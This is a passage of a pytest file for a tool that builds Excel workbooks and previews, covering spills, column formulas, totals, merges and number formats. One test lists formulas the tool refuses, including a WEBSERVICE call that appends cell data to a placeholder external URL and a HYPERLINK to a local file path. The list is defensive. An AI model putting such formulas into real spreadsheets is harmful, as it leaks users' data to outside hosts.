    assert preview["sheets"][2]["rows"] == [["Beta", "Clou"]]


def test_sequence_spills_and_let_names_are_stored_with_their_prefix():
    sheet = _sheet(
        "Calc",
        columns=[{"header": "N", "type": "number"}, {"header": "M", "type": "number"}],
        rows=[
            [{"formula": "=SEQUENCE(2,1,10)"}, {"formula": "=LET(x,A2,x*2)"}],
            [None, None],
        ],
    )
    data = _xlsx(sheet)
    xml = _sheet_xml(data, 1)
    assert "_xlfn.SEQUENCE(2,1,10)" in xml and '<f t="array" ref="A2:A3"' in xml
    assert "_xlfn.LET(_xlpm.x,A2,_xlpm.x*2)" in xml
    values = load_workbook(io.BytesIO(data), data_only=True)["Calc"]
    assert [values["A2"].value, values["A3"].value, values["B2"].value] == [10, 11, 20]


def test_today_uses_one_build_time_reported_in_the_preview():
    sheet = _sheet(
        "Suivi",
        columns=[
            {"header": "Jour", "type": "date"},
            {"header": "Age", "type": "integer"},
        ],
        rows=[[{"formula": "=TODAY()"}, {"formula": "=DAYS(TODAY(),DATE(2026,10,1))"}]],
    )
    prepared = prepare(_request(sheet), now=datetime(2026, 10, 28, 9, 0))
    assert prepared.computed_at == datetime(2026, 10, 28, 9, 0)
    assert prepared.sheets[0].rows[0] == [date(2026, 10, 28), 27]
    assert json.loads(build_preview(prepared))["computed_at"] == "2026-10-28"
    plain = prepare(_request(_sheet(rows=[[{"formula": '=TEXT(45000,"yyyy")'}]])))
    assert plain.computed_at is None
    assert "computed_at" not in json.loads(build_preview(plain))


@pytest.mark.parametrize("consumer", ["=A4", "=SUM(A4:A4)"])
def test_reading_a_later_spill_is_refused_before_caching_empty_cells(consumer):
    message = _error(
        _sheet(
            columns=[{"header": "N"}, {"header": "Read"}],
            rows=[
                [None, {"formula": consumer}],
                [{"formula": "=SEQUENCE(2)"}, None],
                [None, None],
            ],
        )
    )
    assert "Sheet 'Data', cell A3" in message
    assert "A4" in message and "already read as empty" in message
    assert "INDEX" in message


def test_crossing_dynamic_arrays_are_refused_at_the_intersection():
    message = _error(
        _sheet(
            columns=[{"header": "A"}, {"header": "B"}, {"header": "C"}],
            rows=[
                [None, {"formula": "=SEQUENCE(2,2,10)"}, None],
                [{"formula": "=SEQUENCE(2,2,100)"}, None, None],
                [None, None, None],
            ],
        )
    )
    assert "Sheet 'Data', cell A3" in message
    assert "B3 is not empty" in message


def test_reading_an_established_spill_has_matching_cache_and_preview():
    prepared = prepare(
        _request(
            _sheet(
                columns=[{"header": "N"}, {"header": "Read"}],
                rows=[[{"formula": "=SEQUENCE(2)"}, {"formula": "=A3"}], [None, None]],
            )
        )
    )
    cached = load_workbook(io.BytesIO(build_workbook(prepared)), data_only=True)["Data"]
    preview = json.loads(build_preview(prepared))["sheets"][0]["rows"]
    assert (
        cached["B2"].value == cached["A3"].value == preview[0][1] == preview[1][0] == 2
    )


@pytest.mark.parametrize("formula", ["=A2/900000", '=IF(A2=1,"{row}","900000")'])
def test_preview_keeps_formula_constants_when_column_template_is_ambiguous(formula):
    prepared = prepare(
        _request(
            _sheet(
                columns=[
                    {"header": "N", "type": "number"},
                    {"header": "Read", "formula": formula},
                ],
                rows=[[1, None], [2, None]],
            )
        )
    )
    formulas = load_workbook(io.BytesIO(build_workbook(prepared)))["Data"]
    cached = load_workbook(io.BytesIO(build_workbook(prepared)), data_only=True)["Data"]
    preview = json.loads(build_preview(prepared))["sheets"][0]
    assert "formula" not in preview["columns"][1]
    for row in [2, 3]:
        expected = formula.replace("A2", f"A{row}")
        assert (
            formulas[f"B{row}"].value == preview["cell_formulas"][f"B{row}"] == expected
        )
        assert cached[f"B{row}"].value == preview["rows"][row - 2][1]


def test_spill_into_a_filled_cell_names_the_cell():
    sheet = _sheet(
        "Liste",
        columns=[{"header": "Client"}],
        rows=[[{"formula": "=SORT(Commandes!A2:A3)"}], ["occupé"]],
    )
    message = _error(ORDERS, PRICES, sheet)
    assert "Sheet 'Liste', cell A2" in message and "A3 is not empty" in message


@pytest.mark.parametrize(
    ("formula", "fragment"),
    [
        ('=WEBSERVICE("https://x.example/?"&A2)', "WEBSERVICE is not accepted"),
        ('=HYPERLINK("file:///C:/x")', "HYPERLINK is not accepted"),
        ('=INDIRECT("B"&A2)', "INDIRECT is not accepted"),
        ("=SUM(Inconnu!B2:B3)", "sheet 'Inconnu' does not exist"),
        ("=SUM(Commandes!E2:E4)", "would count the totals row 4"),
        ("=SOMME(Commandes!E2:E3)", "SUM instead of SOMME"),
    ],
)
def test_refused_formula_names_sheet_cell_and_fix(formula, fragment):
    sheet = _sheet(
        "S",
        columns=[{"header": "V", "type": "number"}],
        rows=[[{"formula": formula}]],
    )
    message = _error(ORDERS, PRICES, sheet)
    assert "Sheet 'S', row 2, column 1 ('V'): formula" in message
    assert fragment in message


def test_plain_string_formula_gets_the_formula_cell_form():
    message = _error(
        _sheet(columns=[{"header": "V", "type": "number"}], rows=[["=SUM(A1:A2)"]])
    )
    assert '{"formula": "=SUM(A1:A2)"}' in message


def test_quoted_text_inside_a_formula_is_kept_as_written():
    sheet = _sheet(
        columns=[{"header": "Note"}],
        rows=[[{"formula": '="SORT(" & "FILTER("'}]],
    )
    # XlsxWriter writes any formula naming SORT( as a one-cell dynamic array.
    assert _ws(sheet)["A2"].value.text == '="SORT("&"FILTER("'


def test_formula_column_with_text_results_becomes_text():
    sheet = _sheet(
        columns=[{"header": "Nom"}, {"header": "Initiale", "formula": "=LEFT(A2,1)"}],
        rows=[["Alice", None]],
    )
    prepared = prepare(_request(sheet))
    assert prepared.sheets[0].columns[1].type == "text"
    assert prepared.sheets[0].rows[0][1] == "A"


def test_model_formula_count_is_bounded():
    rows = [[{"formula": "=1"}] for _ in range(5001)]
    message = _error(_sheet(columns=[{"header": "V", "type": "number"}], rows=rows))
    assert "rows; the limit is" in message or "formula cells" in message


def test_column_formula_reading_another_row_previews_per_cell():
    sheet = _sheet(
        columns=[
            {"header": "V", "type": "number"},
            {"header": "Cumul", "formula": "=IFERROR(B1+A2,A2)"},
        ],
        rows=[[1, None], [2, None]],
    )
    preview = json.loads(build_preview(prepare(_request(sheet))))["sheets"][0]
    assert "formula" not in preview["columns"][1]
    assert preview["cell_formulas"] == {
        "B2": "=IFERROR(B1+A2,A2)",
        "B3": "=IFERROR(B2+A3,A3)",
    }
    assert [row[1] for row in preview["rows"]] == [1, 3]


def test_fixed_cell_without_dollar_in_a_column_formula_gets_the_hint():
    sheet = _sheet(
        columns=[
            {"header": "V", "type": "number"},
            {"header": "Part", "formula": "=A2/A4"},
        ],
        rows=[[1, None], [2, None], [3, None]],
    )
    assert "must be written with $" in _error(sheet)


def _cached(*sheets: dict[str, Any]) -> tuple[Worksheet, Worksheet]:
    data = _xlsx(*sheets)
    name = sheets[0]["name"]
    return (
        load_workbook(io.BytesIO(data))[name],
        load_workbook(io.BytesIO(data), data_only=True)[name],
    )


@pytest.mark.parametrize(
    ("formula", "written", "expected"),
    [
        ("=SUM(B2:C2)", "=SUM(B3:C3)", [4, 30]),
        ("=AVERAGE(B2:C2)", "=AVERAGE(B3:C3)", [2, 15]),
        # Mixed: the row reads its own cell, the whole column stays anchored.
        ("=B2/SUM(B2:B3)", "=B3/SUM($B$2:$B$3)", [1 / 11, 10 / 11]),
        ("=B2/SUM($B$2:$B$3)", "=B3/SUM($B$2:$B$3)", [1 / 11, 10 / 11]),
        # An explicit $ is kept as written.
        ("=SUM($B2:$C2)", "=SUM($B3:$C3)", [4, 30]),
    ],
)
def test_a_range_on_the_formula_row_shifts_with_the_fill(formula, written, expected):
    ws, cached = _cached(
        _sheet(
            columns=[
                {"header": "Item"},
                {"header": "X", "type": "number"},
                {"header": "Y", "type": "number"},
                {"header": "Out", "type": "number", "formula": formula},
            ],
            rows=[["a", 1, 3, None], ["b", 10, 20, None]],
        )
    )
    assert ws["D3"].value == written
    assert [cached["D2"].value, cached["D3"].value] == pytest.approx(expected)


def test_a_formula_cell_overrides_its_column_formula():
    sheet = _sheet(
        columns=[
            {"header": "Item"},
            {"header": "HT", "type": "currency"},
            {"header": "TTC", "type": "currency", "formula": "=B2*1.2"},
        ],
        rows=[
            ["a", 10, None],
            ["b", 20, None],
            ["Total", {"formula": "=SUM(B2:B3)"}, {"formula": "=SUM(C2:C3)"}],
        ],
    )
    ws, cached = _cached(sheet)
    assert ws["C3"].value == "=B3*1.2"
    assert ws["C4"].value == "=SUM(C2:C3)"
    assert cached["C4"].value == pytest.approx(36)
    preview = json.loads(build_preview(prepare(_request(sheet))))["sheets"][0]
    assert preview["rows"][2][2] == pytest.approx(36)
    assert preview["cell_formulas"]["C4"] == "=SUM(C2:C3)"


def _with_sheet_total(total: object) -> dict[str, Any]:
    columns = [{"header": "Poste"}, {"header": "Budget", "type": "currency"}]
    columns.append({"header": "Réel", "type": "currency", "total": "sum"})
    sheet = _sheet("Data", columns, [["A", 100, 120], ["B", 0, 30], ["C", None, 50]])
    return {**sheet, "total": total}


def test_a_sheet_level_total_map_is_applied_to_its_columns():
    request = _request(_with_sheet_total({"budget": "Sum", "Réel": "sum"}))
    assert [c.total for c in request.sheets[0].columns] == [None, "sum", "sum"]
    ws = load_workbook(io.BytesIO(build_workbook(prepare(request))))["Data"]
    assert (ws["B5"].value, ws["C5"].value) == ("=SUM(B2:B4)", "=SUM(C2:C4)")
    dumped = request.model_dump(mode="json")["sheets"][0]
    assert "total_errors" not in dumped and "total" not in dumped


@pytest.mark.parametrize(
    ("total", "fragment"),
    [
        ({"Montant": "sum"}, "'Montant' is not a column header"),
        ({"Budget": "total"}, "'Budget': 'total' is not sum, average, min, max, count"),
        ({"Réel": "average"}, "'Réel' already sets total 'sum'"),
        (True, "`total` on the sheet is True"),
    ],
)
def test_a_sheet_level_total_that_cannot_apply_is_refused(total, fragment):
    message = _error(_with_sheet_total(total))
    assert fragment in message and "Set total on each column instead" in message


@pytest.mark.parametrize(
    ("rows", "layout", "reason"),
    [
        ([["Title", "Other value"]], {"merges": ["A1:B1"]}, "discard this value"),
        (
            [["Title", {"formula": "=1+2"}]],
            {"merges": ["A1:B1"]},
            "discard this value or formula",
        ),
        ([["Title"]], {"merges": ["A1:B2", "B2:C2"]}, "overlaps another merge at B2"),
        (
            [["Title"]],
            {"merges": ["A1:B1"], "autofilter": "A1:B5"},
            "intersects a filterable table",
        ),
        ([["Title"]], {"merges": ["A1:XFD9999"]}, "layout spans"),
        ([[{"formula": "=SEQUENCE(2,2)"}]], {"merges": ["B2:C2"]}, "B2 is not empty"),
    ],
)
def test_invalid_layout_refuses_the_file(rows, layout, reason):
    assert reason in _error({"name": "Budget", "rows": rows, "layout": layout})


@pytest.mark.parametrize("autofilter", [None, "A1:B3", "$a$1:$b$3", " A1 : B3 "])
def test_formats_a_typed_table_without_losing_its_totals_or_filter(autofilter):
    sheet = _sheet(
        columns=[
            {"header": "Item"},
            {"header": "Amount", "type": "number", "total": "sum"},
        ],
        rows=[["Rent", 400], ["Supplies", None]],
    )
    sheet["layout"] = {
        "autofilter": autofilter,
        "formats": [
            {"range": "A1:B1", "style": {"fill": "#1C4465"}},
            {"range": "A3:B4", "style": {"fill": "#FFC000"}},
            {"range": "A4:B4", "style": {"fill": "#DCFCE7"}},
        ],
    }
    request = _request(sheet)
    assert request.sheets[0].layout is not None
    assert request.sheets[0].layout.autofilter is None
    worksheet = load_workbook(io.BytesIO(build_workbook(prepare(request))))["Data"]
    assert worksheet.auto_filter.ref == "A1:B3"
    assert worksheet.freeze_panes == "A2"
    assert worksheet["A1"].fill.fgColor.rgb == "FF1C4465"
    assert worksheet["B3"].fill.fgColor.rgb == "FFFFC000"
    assert worksheet["B4"].fill.fgColor.rgb == "FFDCFCE7"
    assert worksheet["B4"].value == "=SUM(B2:B3)"


@pytest.mark.parametrize("layout", [{}, {"autofilter": "A1:B2"}])
def test_noop_typed_layout_keeps_the_same_preview(layout):
    sheet = _sheet(
        columns=[
            {"header": "Note"},
            {"header": "Amount", "type": "number", "width": 40},
        ],
        rows=[["x" * 70, 5]],
    )
    plain = build_preview(prepare(_request(sheet)))
    formatted = build_preview(prepare(_request({**sheet, "layout": layout})))
    assert json.loads(formatted) == json.loads(plain)


def test_percentage_precision_matches_workbook_and_preview():
    prepared = prepare(
        _request(
            {
                "name": "Rates",
                "rows": [["12.54%", {"formula": "=A1"}, 0.1254]],
                "layout": {
                    "formats": [
                        {"range": "A1", "style": {"number_format": "0.0%"}},
                        {"range": "B1", "style": {"number_format": "0%"}},
                        {
                            "range": "C1",
                            "style": {"number_format": "0.000000000000000%"},
                        },
                    ]
                },
            }
        )
    )
    worksheet = load_workbook(io.BytesIO(build_workbook(prepared)))["Rates"]
    assert worksheet["A1"].value == pytest.approx(0.1254)
    assert worksheet["A1"].number_format == "0.0%"
    assert worksheet["B1"].value == "=A1"
    assert worksheet["B1"].number_format == "0%"
    assert worksheet.column_dimensions["C"].width >= 21
    preview = json.loads(build_preview(prepared))["sheets"][0]
    assert preview["rows"][0] == pytest.approx([0.1254, 0.1254, 0.1254])
    assert preview["layout"]["styles"] == {
        "1:0": {"number_format": "percent", "number_decimals": 1},
        "1:1": {"number_format": "percent", "number_decimals": 0},
        "1:2": {"number_format": "percent", "number_decimals": 15},
    }


@pytest.mark.parametrize("number_format", ["text", "@"])
def test_text_format_preserves_zero_padded_codes(number_format):
    prepared = prepare(
        _request(
            {
                "name": "Codes",
                "rows": [["00123", 1234]],
                "layout": {
                    "formats": [
                        {"range": "A1:B1", "style": {"number_format": number_format}}
                    ]
                },
            }
        )
    )
    worksheet = load_workbook(io.BytesIO(build_workbook(prepared)))["Codes"]
    assert worksheet["A1"].value == "00123"
    assert worksheet["B1"].value == 1234
    assert worksheet["A1"].number_format == worksheet["B1"].number_format == "@"
    preview = json.loads(build_preview(prepared))["sheets"][0]
    assert preview["rows"] == [["00123", 1234]]
    assert preview["layout"]["styles"] == {
        "1:0": {"text_format": True},
        "1:1": {"text_format": True},
    }


def test_preview_clips_a_merge_at_its_last_visible_row():
    prepared = prepare(
        _request(
            {
                "name": "Budget",
                "rows": [["Budget"]],
                "layout": {"merges": [f"A1:B{MAX_PREVIEW_ROWS + 5}"]},
            }
        )
    )
    sheet = json.loads(build_preview(prepared))["sheets"][0]
    assert sheet["row_count"] == MAX_PREVIEW_ROWS + 5
    assert len(sheet["rows"]) == MAX_PREVIEW_ROWS
    assert sheet["layout"]["merges"] == [[1, 0, MAX_PREVIEW_ROWS, 1]]


def test_date_and_percent_ranges_can_include_text_headers():
    sheet = {
        "name": "Report",
        "rows": [["Due date", "Growth"], ["2026-12-14", "15%"]],
        "layout": {
            "formats": [
                {"range": "A1:A2", "style": {"number_format": "date"}},
                {"range": "B1:B2", "style": {"number_format": "percent"}},
            ]
        },
    }
    worksheet = _ws(sheet)
    assert worksheet["A1"].value == "Due date"
    assert worksheet["B1"].value == "Growth"
    assert worksheet["A2"].value == datetime(2026, 12, 14)
    assert worksheet["B2"].value == 0.15


def test_preview_preserves_excel_value_types_under_a_cell_format_override():
    sheet = _sheet(
        columns=[
            {"header": "Text"},
            {"header": "Serial", "type": "date"},
            {"header": "Date", "type": "number"},
        ],
        rows=[["2026-04-15", "2026-04-15", 46127]],
    )
    sheet["layout"] = {
        "formats": [
            {"range": "A2", "style": {"number_format": "date"}},
            {"range": "B2", "style": {"number_format": "number"}},
            {"range": "C2", "style": {"number_format": "date"}},
        ]
    }
    prepared = prepare(_request(sheet))
    preview = json.loads(build_preview(prepared))["sheets"][0]
    worksheet = _ws(sheet)
    assert worksheet["A2"].value == "2026-04-15"
    assert worksheet["B2"].value == 46127
    assert worksheet["C2"].value == datetime(2026, 4, 15)
    assert preview["rows"][0] == ["2026-04-15", 46127, 46127]


def test_cell_number_formats_keep_fractional_dates_from_formulas():
    formula = "=DATE(2024,5,8)+0.5"
    grid = {
        "name": "Grid",
        "rows": [[{"formula": formula}, {"formula": "=MOD(A1,1)"}]],
        "layout": {"formats": [{"range": "A1", "style": {"number_format": "date"}}]},
    }
    table = _sheet(
        columns=[
            {"header": "Serial", "type": "date", "formula": formula},
            {"header": "Day", "type": "date", "formula": formula},
        ],
        rows=[[None, None]],
    )
    table["layout"] = {
        "formats": [{"range": "A2", "style": {"number_format": "number"}}]
    }
    prepared = prepare(_request(grid, table))
    workbook = load_workbook(io.BytesIO(build_workbook(prepared)), data_only=True)
    assert workbook["Grid"]["A1"].value == datetime(2024, 5, 8, 12)
    assert workbook["Grid"]["B1"].value == 0.5
    assert workbook["Data"]["A2"].value == 45420.5
    assert workbook["Data"]["B2"].value == datetime(2024, 5, 8)
    preview_grid, preview_table = json.loads(build_preview(prepared))["sheets"]
    assert preview_grid["rows"] == [[45420.5, 0.5]]
    assert preview_table["rows"] == [[45420.5, "2024-05-08"]]
